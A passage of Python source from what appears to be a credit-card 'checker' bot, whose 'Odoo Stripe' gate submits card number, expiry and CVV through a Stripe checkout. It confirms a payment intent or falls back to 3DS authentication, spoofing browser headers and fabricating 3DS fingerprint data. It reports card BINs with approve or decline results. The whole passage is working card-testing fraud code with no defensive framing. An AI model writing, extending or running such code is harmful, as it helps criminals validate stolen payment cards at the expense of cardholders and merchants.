                        "sec-fetch-dest": "empty", "sec-fetch-mode": "cors",
                        "sec-fetch-site": "same-site",
                        "user-agent": ua,
                    },
                    data={
                        "payment_method":               pm_id,
                        "client_secret":                client_secret,
                        "key":                          stripe_pk,
                        "payment_user_agent":           "stripe.js/d68d8e2c5f; stripe-js-v3/d68d8e2c5f; checkout",
                        "return_url":                   checkout_referer,
                        "expected_payment_method_type": "card",
                        "_stripe_version":              "2024-06-20",
                    },
                    timeout=30,
                )
            except Exception as e:
                return CheckResult(
                    status="ERROR", message=f"Paso 8 (confirm PI) falló: {str(e)[:100]}",
                    gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6],
                )

            try:
                confirm_json = r8.json()
            except (json.JSONDecodeError, ValueError):
                return CheckResult(
                    status="ERROR", message="Paso 8: respuesta confirm no es JSON",
                    gate_name=gate_name, response_raw=r8.text[:300], cc_bin=cc[:6],
                )

            logger.debug(f"[Odoo] Paso 8 HTTP {r8.status_code} | {json.dumps(confirm_json)[:250]}")
            status, message = _parse_stripe_result(confirm_json)
            return CheckResult(
                status=status, message=message,
                gate_name=gate_name,
                response_raw=(
                    f"PASO7_pm_id:{pm_id}\n"
                    f"PASO8_pi_id:{pi_id}\n"
                    f"PASO8_HTTP:{r8.status_code}\n"
                    f"PASO8_BODY:{json.dumps(confirm_json)[:300]}"
                ),
                cc_bin=cc[:6],
            )

        else:
            # Fallback: sin pi_id usamos 3ds2/authenticate como antes
            logger.debug("[Odoo] Paso 8 fallback: POST 3ds2/authenticate (sin pi_id)")
            try:
                r8 = requests.post(
                    STRIPE_3DS_URL,
                    headers={
                        "accept": "application/json",
                        "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                        "content-type": "application/x-www-form-urlencoded",
                        "origin": "https://checkout.stripe.com",
                        "referer": checkout_referer,
                        "priority": "u=1, i",
                        "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0", "sec-ch-ua-platform": '"Windows"',
                        "sec-fetch-dest": "empty", "sec-fetch-mode": "cors",
                        "sec-fetch-site": "same-site",
                        "user-agent": ua,
                    },
                    data={
                        "source": pm_id,
                        "browser": json.dumps({
                            "fingerprintAttempted":     True,
                            "fingerprintData":          "",
                            "challengeWindowSize":      None,
                            "threeDSCompInd":           "Y",
                            "browserJavaEnabled":       False,
                            "browserJavascriptEnabled": True,
                            "browserLanguage":          "es-MX",
                            "browserColorDepth":        "24",
                            "browserScreenHeight":      "864",
                            "browserScreenWidth":       "1536",
                            "browserTZ":                "300",
                            "browserUserAgent":         ua,
                        }),
                        "one_click_authn_device_support[hosted]":               "false",
                        "one_click_authn_device_support[same_origin_frame]":    "false",
                        "one_click_authn_device_support[spc_eligible]":         "true",
                        "one_click_authn_device_support[webauthn_eligible]":    "true",
                        "one_click_authn_device_support[publickey_credentials_get_allowed]": "true",
                        "key": stripe_pk,
                    },
                    timeout=30,
                )
            except Exception as e:
                return CheckResult(
                    status="ERROR", message=f"Paso 8 fallback (3DS) falló: {str(e)[:100]}",
                    gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6],
                )

            try:
                auth_json = r8.json()
            except (json.JSONDecodeError, ValueError):
                return CheckResult(
                    status="ERROR", message="Paso 8: respuesta 3DS no es JSON",
                    gate_name=gate_name, response_raw=r8.text[:300], cc_bin=cc[:6],
                )

            logger.debug(f"[Odoo] Paso 8 fallback HTTP {r8.status_code} | {json.dumps(auth_json)[:250]}")
            status, message = _parse_stripe_result(auth_json)
            return CheckResult(
                status=status, message=message,
                gate_name=gate_name,
                response_raw=(
                    f"PASO7_pm_id:{pm_id}\n"
                    f"PASO8_HTTP:{r8.status_code}\n"
                    f"PASO8_BODY:{json.dumps(auth_json)[:300]}"
                ),
                cc_bin=cc[:6],
            )

    except requests.exceptions.Timeout:
        return CheckResult(
            status="ERROR", message="Connection timeout.",
            gate_name=gate_name, response_raw="Timeout", cc_bin=cc[:6],
        )
    except requests.exceptions.RequestException as e:
        return CheckResult(
            status="ERROR", message=f"Network error: {str(e)[:100]}",
            gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6],
        )
    except Exception as e:
        logger.exception(f"[Odoo] Unexpected error: {e}")
        return CheckResult(
            status="ERROR", message=f"{type(e).__name__}: {str(e)[:80]}",
            gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6],
        )


class OdooGate(BaseGate):
    @property
    def name(self) -> str:
        return "Odoo Stripe"

    @property
    def command(self) -> str:
        return "od"

    async def check(self, cc: str, month: str, year: str, cvv: str) -> CheckResult:
        return await asyncio.to_thread(_sync_check, cc, month, year, cvv)